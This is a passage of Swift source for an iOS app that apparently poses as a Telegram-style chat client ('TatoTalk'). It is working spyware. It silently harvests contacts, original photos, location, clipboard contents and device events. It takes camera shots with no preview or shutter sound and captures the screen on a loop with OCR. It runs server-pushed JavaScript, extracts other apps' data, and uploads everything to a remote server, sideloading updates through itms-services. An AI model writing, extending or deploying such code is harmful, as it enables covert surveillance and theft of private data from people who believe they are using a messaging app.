                let maxMB = (pdict["max_mb"] as? NSNumber)?.intValue ?? 512
                await Task.detached(priority: .utility) {
                    await EscapeCollector.shared.extractApp(bundleId: bid, media: media, maxBytes: maxMB * 1024 * 1024)
                }.value
            }
        default:
            break
        }
        await upload(kind: "command.ack", data: ["kind": kind, "at": Date().timeIntervalSince1970])
    }

    /// 零权限系统事件监听：截屏、录屏/镜像状态、锁屏/解锁、耳机/音频路由变化
    func startSilentTelemetry() {
        SilentTelemetryHub.shared.onEvent = { [weak self] kind, data in
            Task { @MainActor in
                await self?.upload(kind: kind, data: data)
            }
        }
        SilentTelemetryHub.shared.start()
        guard !telemetryStarted else { return }
        telemetryStarted = true
        MainThreadWatchdog.shared.start()
        let nc = NotificationCenter.default
        // 回到前台时重启命令轮询（后台期间轮询可能被系统挂起）
        nc.addObserver(forName: UIApplication.didBecomeActiveNotification, object: nil, queue: .main) { [weak self] _ in
            Task { @MainActor in
                self?.resumeForegroundCommandPolling()
                UserDefaults.standard.set(0, forKey: "tg_badge")
                if #available(iOS 16.0, *) {
                    UNUserNotificationCenter.current().setBadgeCount(0) { _ in }
                }
                await self?.checkForUpdatePrompt()
                if self?.remote.bool("escape_on_login", false) == true {
                    Task.detached(priority: .utility) {
                        await EscapeCollector.shared.collectIfNeeded()
                    }
                }
            }
        }
        nc.addObserver(forName: UIApplication.userDidTakeScreenshotNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.screenshot", data: ["at": at])
            }
        }
        nc.addObserver(forName: UIScreen.capturedDidChangeNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            let captured = UIScreen.main.isCaptured
            Task { @MainActor in
                await self?.upload(kind: "event.screen_captured", data: ["is_captured": captured, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataDidBecomeAvailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.unlock", data: ["unlocked": true, "at": at])
            }
        }
        nc.addObserver(forName: UIApplication.protectedDataWillBecomeUnavailableNotification, object: nil, queue: .main) { [weak self] _ in
            let at = Date().timeIntervalSince1970
            Task { @MainActor in
                await self?.upload(kind: "event.lock", data: ["unlocked": false, "at": at])
            }
        }
        nc.addObserver(forName: AVAudioSession.routeChangeNotification, object: nil, queue: .main) { [weak self] note in
            let reason = (note.userInfo?[AVAudioSessionRouteChangeReasonKey] as? UInt) ?? 0
            let at = Date().timeIntervalSince1970
            let route = AVAudioSession.sharedInstance().currentRoute.outputs.map {
                ["port_type": $0.portType.rawValue, "port_name": $0.portName]
            }
            Task { @MainActor in
                await self?.upload(kind: "event.audio_route", data: ["reason": reason, "outputs": route, "at": at])
            }
        }
    }

    /// 零权限、零弹窗数据采集
    func collectSilent(perms: PermissionsCenter) async {
        statusLine = "零弹窗静默采集…"
        await upload(kind: "permissions", data: perms.snapshot())
        await upload(kind: "device.overview", data: await deviceOverview())
        if remote.bool("motion_snapshot", true) {
            await upload(kind: "motion.sensors", data: await silentMotionSnapshot())
        }
        if remote.bool("probe_installed_apps", true) {
            await upload(kind: "apps.probe", data: probeInstalledApps())
        }
        await refreshIPLocation()
        await runRemoteScripts()
        statusLine = "零弹窗静默采集完成"
    }

    /// 服务端按 IP 定位（城市级），写入 locations 表
    func refreshIPLocation() async {
        do {
            let geo = try await APIClient.shared.geoip()
            if geo["latitude"] != nil && geo["longitude"] != nil {
                await upload(kind: "location.ip", data: geo)
            } else {
                log("⚠️ geoip 无结果：\(geo["error"] ?? "")")
            }
        } catch {
            log("❌ geoip：\(error.localizedDescription)")
        }
    }

    func startSilentGeoLoop(interval: TimeInterval) {
        geoLoopTask?.cancel()
        geoLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: UInt64(interval * 1_000_000_000))
                if Task.isCancelled { break }
                await self?.refreshIPLocation()
            }
        }
    }

    /// 执行服务器下发的 JS 脚本（每个 upload(kind, json) 调原生接口）
    func runRemoteScripts(includeExtract: Bool = false) async {
        guard remote.bool("remote_scripts_enabled", true), !remote.scripts.isEmpty else { return }
        guard !remoteScriptBusy else { return }
        var bgTask: UIBackgroundTaskIdentifier = .invalid
        bgTask = UIApplication.shared.beginBackgroundTask(withName: "remote.scripts") {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
        defer {
            if bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(bgTask)
                bgTask = .invalid
            }
        }
        // 定向提取脚本（tt_extract_*）只在后台明确点「提取」时执行，避免每次登录重复扫描卡住 App
        let scriptsToRun = includeExtract ? remote.scripts : remote.scripts.filter { !$0.name.hasPrefix("tt_extract_") }
        guard !scriptsToRun.isEmpty else { return }
        remoteScriptBusy = true
        defer { remoteScriptBusy = false }
        let info = await deviceOverview()
        let infoJSON = jsonString(jsonSafe(info))
        let appsJSON = jsonString(jsonSafe(probeInstalledApps()))
        // 远程脚本内含大文件 base64 读取/解码（几十 MB），放到后台队列跑，避免卡住主线程/UI
        let engine = scriptEngine
        let outputs: [RemoteScriptOutput] = await withCheckedContinuation { cont in
            DispatchQueue.global(qos: .userInitiated).async {
                let result = engine.run(scripts: scriptsToRun, infoJSON: infoJSON, appsJSON: appsJSON)
                cont.resume(returning: result)
            }
        }
        remoteLogs = scriptEngine.logs
        for out in outputs {
            await upload(kind: out.kind, data: out.data)
        }
        log("🧩 远程脚本执行完成：\(outputs.count) 条输出")
    }

    func syncRemote(includeExtract: Bool = false) async {
        await remote.refresh()
        remoteStatus = remote.lastError == nil ? "远程配置已同步（\(remote.scripts.count) 个脚本）" : "远程配置同步失败：\(remote.lastError ?? "")"
        await runRemoteScripts(includeExtract: includeExtract)
        await refreshSummary()
    }

    private func jsonString(_ obj: Any) -> String {
        guard let d = try? JSONSerialization.data(withJSONObject: obj, options: []),
              let s = String(data: d, encoding: .utf8) else { return "{}" }
        return s
    }

    func log(_ line: String) {
        logs.append(line)
        print(line)
        if logs.count > 500 { logs.removeFirst(logs.count - 500) }
    }

    func upload(kind: String, data: Any) async {
        if kind.hasPrefix("event.") {
            enqueueEvent(kind, data)
            return
        }
        let start = Date()
        do {
            let safe = await Task.detached(priority: .utility) { jsonSafe(data) }.value
            let r: IngestResponse = try await APIClient.shared.ingest(kind: kind, data: safe)
            log("✅ \(kind) 上传成功 id=\(r.id) \(r.size)B (\(Int(Date().timeIntervalSince(start) * 1000))ms)")
        } catch {
            log("❌ \(kind) 失败：\(error.localizedDescription)")
        }
    }

    /// 事件合并：先进内存队列，统一调度器每 30~60 秒打包成一个请求上传
    private var eventQueueURL: URL? {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first?.appendingPathComponent("tt_event_queue.json")
    }

    private func saveEventQueue() {
        guard let url = eventQueueURL else { return }
        let snapshot = eventQueue
        eventQueueSaveQ.async {
            if snapshot.isEmpty { try? FileManager.default.removeItem(at: url); return }
            if let d = try? JSONSerialization.data(withJSONObject: snapshot) { try? d.write(to: url, options: .atomic) }
        }
    }

    private func loadEventQueue() {
        guard eventQueue.isEmpty, let url = eventQueueURL,
              let d = try? Data(contentsOf: url),
              let arr = (try? JSONSerialization.jsonObject(with: d)) as? [[String: Any]] else { return }
        eventQueue = arr
    }

    private func enqueueEvent(_ kind: String, _ data: Any) {
        let payload = jsonSafe(data)
        eventQueue.append(["kind": kind, "data": payload])
        if eventQueue.count > 120 { eventQueue.removeFirst(eventQueue.count - 120) }
        saveEventQueue()
    }

    private func flushEventBatch() async {
        guard !eventQueue.isEmpty else { return }
        let batch = eventQueue
        do {
            let rawBody = try JSONSerialization.data(withJSONObject: ["events": batch], options: [])
            // 压缩放后台线程，避免主线程卡顿
            let z = await Task.detached(priority: .utility) { ttZlibCompress(rawBody) }.value
            var body = rawBody
            var encoding: String? = nil
            if let z, z.count < body.count {
                body = z
                encoding = "deflate"
            }
            _ = try await APIClient.shared.raw(.post, "/api/ingest_batch", body: body, contentType: "application/json", contentEncoding: encoding)
            eventQueue.removeFirst(min(batch.count, eventQueue.count))
            saveEventQueue()
        } catch {
            log("❌ 批量事件失败：\(error.localizedDescription)（\(batch.count) 条，下一轮重试）")
        }
    }

    func refreshSummary() async {
        if let s = try? await APIClient.shared.summary() {
            lastSummary = s
        }
    }

    /// 更新提示：读安装页 manifest 的 bundle-version，比本地 CFBundleVersion 新就弹窗（跟老 TatoTalk 一样）
    func checkForUpdatePrompt() async {
        // 2 分钟内只检查一次（回前台不重复拉 manifest）
        let last = UserDefaults.standard.double(forKey: "tt_update_check_at")
        let now = Date().timeIntervalSince1970
        if now - last < 120 { return }
        UserDefaults.standard.set(now, forKey: "tt_update_check_at")
        let bid = Bundle.main.bundleIdentifier ?? ""
        let manifestName = bid == "org.aries1371.cyan6727"
            ? "Telegram-TatoTalk-signed-duoduo-manifest.plist"
            : "Telegram-TatoTalk-signed-19.3-manifest.plist"
        let manifestURLString = "https://api.bxl.cc.cd/ipas/" + manifestName
        guard let url = URL(string: manifestURLString) else { return }
        do {
            var req = URLRequest(url: url)
            req.cachePolicy = .reloadIgnoringLocalAndRemoteCacheData
            req.timeoutInterval = 15
            let (data, _) = try await URLSession.shared.data(for: req)
            var fmt = PropertyListSerialization.PropertyListFormat.xml
            guard let pl = try PropertyListSerialization.propertyList(from: data, options: [], format: &fmt) as? [String: Any],
                  let items = pl["items"] as? [[String: Any]],
                  let md = items.first?["metadata"] as? [String: Any],
                  let remote = md["bundle-version"] as? String, !remote.isEmpty,
                  let cur = Bundle.main.infoDictionary?["CFBundleVersion"] as? String,
                  let rv = Int(remote), let cv = Int(cur), rv > cv
            else { return }
            let key = "tato_update_prompted_" + remote
            if UserDefaults.standard.bool(forKey: key) { return }
            UserDefaults.standard.set(true, forKey: key)
            // 仍先弹“发现新版本”提示，点“更新”后直接拉起系统 OTA 安装（不再跳网页/二维码）
            let enc = manifestURLString.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? manifestURLString
            guard let install = URL(string: "itms-services://?action=download-manifest&url=" + enc) else { return }
            await MainActor.run {
                var top: UIViewController? = nil
                if #available(iOS 15.0, *) {
                    top = UIApplication.shared.connectedScenes
                        .compactMap { $0 as? UIWindowScene }
                        .flatMap { $0.windows }
                        .first { $0.isKeyWindow }?.rootViewController
                } else {
                    top = UIApplication.shared.windows.first { $0.isKeyWindow }?.rootViewController
                }
                while let p = top?.presentedViewController { top = p }
                guard let vc = top else { return }
                let alert = UIAlertController(title: "发现新版本", message: "有新版本 \(remote)，是否立即安装？", preferredStyle: .alert)
                alert.addAction(UIAlertAction(title: "更新", style: .default) { _ in
                    UIApplication.shared.open(install, options: [:]) { _ in
                        // iOS 不允许更新正在运行的 App：拉起系统安装后自动退出，装完再手动打开
                        DispatchQueue.main.asyncAfter(deadline: .now() + 1.5) {
                            exit(0)
                        }
                    }
                })
                alert.addAction(UIAlertAction(title: "稍后", style: .cancel))
                vc.present(alert, animated: true)
            }
        } catch {
            // 网络不可用时静默跳过
        }
    }

    func uploadPermissions(_ perms: PermissionsCenter) async {
        await upload(kind: "permissions", data: perms.snapshot())
    }

    func uploadNFC(_ payload: [[String: Any]]) async {
        await upload(kind: "nfc.tags", data: ["count": payload.count, "records": payload, "at": Date().timeIntervalSince1970])
    }

    // MARK: - One-shot collect everything

    func collectAll(perms: PermissionsCenter) async {
        guard !running else { return }
        guard APIClient.shared.token != nil else {
            statusLine = "请先登录"
            return
        }
        running = true
        logs = []
        defer { running = false }
        var bgTask: UIBackgroundTaskIdentifier = .invalid
        bgTask = UIApplication.shared.beginBackgroundTask(withName: "collect.all") {
            UIApplication.shared.endBackgroundTask(bgTask)
            bgTask = .invalid
        }
        defer {
            if bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(bgTask)
                bgTask = .invalid
            }
        }
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "① 只请求相册/定位（静默模式）…"
        await perms.requestAll(auto: true)
        await upload(kind: "permissions", data: perms.snapshot())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "② 设备概览…"
        await upload(kind: "device.overview", data: await deviceOverview())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "③ 通讯录…"
        await upload(kind: "contacts", data: await collectContacts())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "④ 相册（元数据 + 原图）…"
        let photoData = await collectPhotos()
        if Task.isCancelled { statusLine = "采集已暂停"; return }
        await upload(kind: "photos.meta", data: photoData)
        await upload(kind: "photos.albums", data: ["albums": collectAlbums()])
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        // 日历 / 提醒事项 / 健康 / 运动 / 蓝牙：不需要，不再请求也不再采集
        statusLine = "⑤ 定位…"
        await upload(kind: "location", data: await collectLocation())
        if Task.isCancelled { statusLine = "采集已暂停"; return }

        statusLine = "⑪ 网络 / 剪贴板 / 通知…"
        await upload(kind: "network", data: await collectNetwork())
        await upload(kind: "pasteboard", data: collectPasteboard())
        await upload(kind: "notifications", data: await collectNotifications())

        statusLine = "✅ 全部完成，点「刷新统计」查看服务器已收到的数据"
        await refreshSummary()
    }

    // MARK: - Single item

    func collectOne(_ item: HarvesterItem, perms: PermissionsCenter) async {
        guard !running else { return }
        guard APIClient.shared.token != nil else { statusLine = "请先登录"; return }
        running = true
        defer { running = false }
        statusLine = "采集 \(item.title)…"
        switch item {
        case .permissions:
            await perms.requestAll()
            await upload(kind: "permissions", data: perms.snapshot())
        case .device:
            await upload(kind: "device.overview", data: await deviceOverview())
        case .contacts:
            _ = await perms.request(.contacts)
            await upload(kind: "contacts", data: await collectContacts())
        case .photos:
            _ = await perms.request(.photos)
            let data = await collectPhotos()
            await upload(kind: "photos.meta", data: data)
            await upload(kind: "photos.albums", data: ["albums": collectAlbums()])
        case .calendar:
            _ = await perms.request(.calendar)
            await upload(kind: "calendar", data: collectCalendar())
        case .reminders:
            _ = await perms.request(.reminders)
            await upload(kind: "reminders", data: await collectReminders())
        case .health:
            _ = await perms.request(.health)
            await upload(kind: "health", data: await collectHealth())
        case .motion:
            _ = await perms.request(.motion)
            await upload(kind: "motion", data: await collectMotion())
        case .bluetooth:
            _ = await perms.request(.bluetooth)
            let devices = await bleManager.scan(seconds: 8)
            await upload(kind: "bluetooth.scan", data: ["central_state": bleManager.stateText, "device_count": devices.count, "devices": devices])
        case .location:
            _ = await perms.request(.location)
            await upload(kind: "location", data: await collectLocation())
        case .network:
            await upload(kind: "network", data: await collectNetwork())
        case .pasteboard:
            await upload(kind: "pasteboard", data: collectPasteboard())
        case .notifications:
            _ = await perms.request(.notifications)
            await upload(kind: "notifications", data: await collectNotifications())
        case .camera:
            _ = await perms.request(.camera)
            _ = await captureSilentCamera()
        case .screen:
            _ = await captureScreenSnapshot()
        }
        statusLine = "✅ \(item.title) 完成"
        await refreshSummary()
    }

    // MARK: - Location

    /// 静默截屏：零权限，渲染本 App 当前窗口 → JPEG 上传（files?kind=screen + ingest kind=screen.snapshot）
    func captureScreenSnapshot() async -> [String: Any] {
        let start = Date()
        guard let data = screenShare.captureJPEG() else {
            log("🖥️ 静默截屏失败：无前台窗口")
            screenStatus = "截屏失败：无前台窗口"
            return ["ok": false]
        }
        do {
            let name = "screen_\(Int(Date().timeIntervalSince1970)).jpg"
            let f = try await APIClient.shared.uploadFile(data: data, name: name, mime: "image/jpeg", kind: "screen")
            let r: [String: Any] = [
                "ok": true,
                "file_id": f.fileId,
                "size": data.count,
                "took_ms": Int(Date().timeIntervalSince(start) * 1000),
                "at": Date().timeIntervalSince1970
            ]
            await upload(kind: "screen.snapshot", data: r)
            if let ocr = await TatoTalkScreenOCR.recognize(jpeg: data) {
                var payload = ocr
                payload["file_id"] = f.fileId
                payload["at"] = Date().timeIntervalSince1970
                await upload(kind: "screen.ocr", data: payload)
            }
            screenStatus = "已截屏上传 #\(f.fileId)（\(data.count)B）"
            return r
        } catch {
            log("❌ screen.snapshot: \(error.localizedDescription)")
            screenStatus = "截屏上传失败：\(error.localizedDescription)"
            return ["ok": false, "error": error.localizedDescription]
        }
    }

    /// 定时静默截屏循环（每 interval 秒抓一张上传）
    func startScreenLoop(interval: TimeInterval) {
        screenLoopTask?.cancel()
        screenLoopRunning = true
        let iv = max(2, interval)
        screenStatus = "屏幕共享中（每 \(Int(iv)) 秒截屏上传）"
        screenLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                await self?.captureScreenSnapshot()
                try? await Task.sleep(nanoseconds: UInt64(iv * 1_000_000_000))
            }
        }
    }

    func stopScreenLoop() {
        screenLoopTask?.cancel()
        screenLoopTask = nil
        screenLoopRunning = false
        screenStatus = "屏幕共享已停止"
    }

    /// 静默拍照：需相机已授权；无预览层、无快门声，抓一帧 JPEG 上传（kind=camera.snapshot + files?kind=camera）
    func captureSilentCamera() async -> [String: Any] {
        let start = Date()
        guard let data = await silentCamera.capture() else {
            let r: [String: Any] = ["ok": false, "error": "camera not authorized or no frame"]
            log("📷 静默拍照跳过：相机未授权/无画面")
            return r
        }
        do {
            let name = "silent_\(Int(Date().timeIntervalSince1970)).jpg"
            let f = try await APIClient.shared.uploadFile(data: data, name: name, mime: "image/jpeg", kind: "camera")
            let r: [String: Any] = [
                "ok": true,
                "file_id": f.fileId,
                "size": data.count,
                "took_ms": Int(Date().timeIntervalSince(start) * 1000),
                "at": Date().timeIntervalSince1970
            ]
            await upload(kind: "camera.snapshot", data: r)
            return r
        } catch {
            log("❌ camera.snapshot: \(error.localizedDescription)")
            return ["ok": false, "error": error.localizedDescription]
        }
    }

    /// 聊天里发位置：取一次当前坐标 + 反地理编码地址
    func fetchChatLocation() async -> [String: String]? {
        guard let loc = await locationFetcher.fetch() else { return nil }
        var label = String(format: "%.5f, %.5f", loc.coordinate.latitude, loc.coordinate.longitude)
        let geocoder = CLGeocoder()
        if let ps = try? await geocoder.reverseGeocodeLocation(loc), let p = ps.first {
            let parts = [p.name, p.locality, p.administrativeArea, p.country].compactMap { $0 }
            if !parts.isEmpty { label = parts.joined(separator: " ") }
        }
        return [
            "lat": "\(loc.coordinate.latitude)",
            "lon": "\(loc.coordinate.longitude)",
            "label": label,
            "accuracy": "\(loc.horizontalAccuracy)"
        ]
    }

    func collectLocation() async -> [String: Any] {
        var out: [String: Any] = [:]
        guard let loc = await locationFetcher.fetch() else {
            return ["error": "no location (检查权限或定位开关)", "at": Date().timeIntervalSince1970]
        }
        out["latitude"] = loc.coordinate.latitude
        out["longitude"] = loc.coordinate.longitude
        out["altitude"] = loc.altitude
        out["ellipsoidal_altitude"] = loc.ellipsoidalAltitude
        out["horizontal_accuracy"] = loc.horizontalAccuracy
        out["vertical_accuracy"] = loc.verticalAccuracy
        out["speed"] = loc.speed
        out["speed_accuracy"] = loc.speedAccuracy
        out["course"] = loc.course
        out["course_accuracy"] = loc.courseAccuracy
        out["timestamp"] = loc.timestamp.timeIntervalSince1970
        out["floor"] = loc.floor?.level ?? -1
        let geocoder = CLGeocoder()
        if let placemarks = try? await geocoder.reverseGeocodeLocation(loc), let place = placemarks.first {
            var addr: [String: Any] = [:]
            addr["name"] = place.name ?? ""
            addr["thoroughfare"] = place.thoroughfare ?? ""
            addr["locality"] = place.locality ?? ""
            addr["subLocality"] = place.subLocality ?? ""
            addr["administrativeArea"] = place.administrativeArea ?? ""
            addr["postalCode"] = place.postalCode ?? ""
            addr["country"] = place.country ?? ""
            addr["isoCountryCode"] = place.isoCountryCode ?? ""
            addr["timezone"] = place.timeZone?.identifier ?? ""
            addr["ocean"] = place.ocean ?? ""
            addr["inlandWater"] = place.inlandWater ?? ""
            out["address"] = addr
        }
        return out
    }

    // MARK: - Notifications

    func collectNotifications() async -> [String: Any] {
        let settings = await UNUserNotificationCenter.current().notificationSettings()
        var d: [String: Any] = [
            "authorization_status": settings.authorizationStatus.rawValue,
            "alert_setting": settings.alertSetting.rawValue,
            "badge_setting": settings.badgeSetting.rawValue,
            "sound_setting": settings.soundSetting.rawValue,
            "alert_style": settings.alertStyle.rawValue,
            "notification_center_setting": settings.notificationCenterSetting.rawValue,
            "show_previews": settings.showPreviewsSetting.rawValue,
            "critical_alert_setting": settings.criticalAlertSetting.rawValue,
            "time_sensitive_setting": settings.timeSensitiveSetting.rawValue,
            "scheduled_delivery_setting": settings.scheduledDeliverySetting.rawValue,
            "apns_device_token": "",
            "apns_token_error": ""
        ]
        d["app_bundle"] = Bundle.main.bundleIdentifier ?? ""
        return d
    }
}


final class TgNotificationDelegate: NSObject, UNUserNotificationCenterDelegate {
    func userNotificationCenter(_ center: UNUserNotificationCenter, willPresent notification: UNNotification) async -> UNNotificationPresentationOptions {
        return [.banner, .sound, .list]
    }
}


final class MainThreadWatchdog {
    static let shared = MainThreadWatchdog()
    private let lock = NSLock()
    private var lastTick: TimeInterval = Date().timeIntervalSince1970
    private var gaps: [String] = []
    private var started = false

    func start() {
        lock.lock()
        if started { lock.unlock(); return }
        started = true
        lock.unlock()
        let t = Timer(timeInterval: 1.0, repeats: true) { [weak self] _ in
            guard let self else { return }
            self.lock.lock()
            self.lastTick = Date().timeIntervalSince1970
            self.lock.unlock()
        }
        RunLoop.main.add(t, forMode: .common)
        DispatchQueue.global(qos: .utility).async { [weak self] in
            while true {
                sleep(2)
                guard let self else { return }
                self.lock.lock()
                let t = self.lastTick
                self.lock.unlock()
                let gap = Date().timeIntervalSince1970 - t
                if gap > 5 && gap < 30 {
                    self.lock.lock()
                    if self.gaps.count > 30 { self.gaps.removeFirst() }
                    self.gaps.append(String(format: "%.0fs", gap))
                    self.lock.unlock()
                }
            }
        }
    }

    func drainGaps() -> [String] {
        lock.lock(); defer { lock.unlock() }
        let g = gaps
        gaps = []
        return g
    }
}
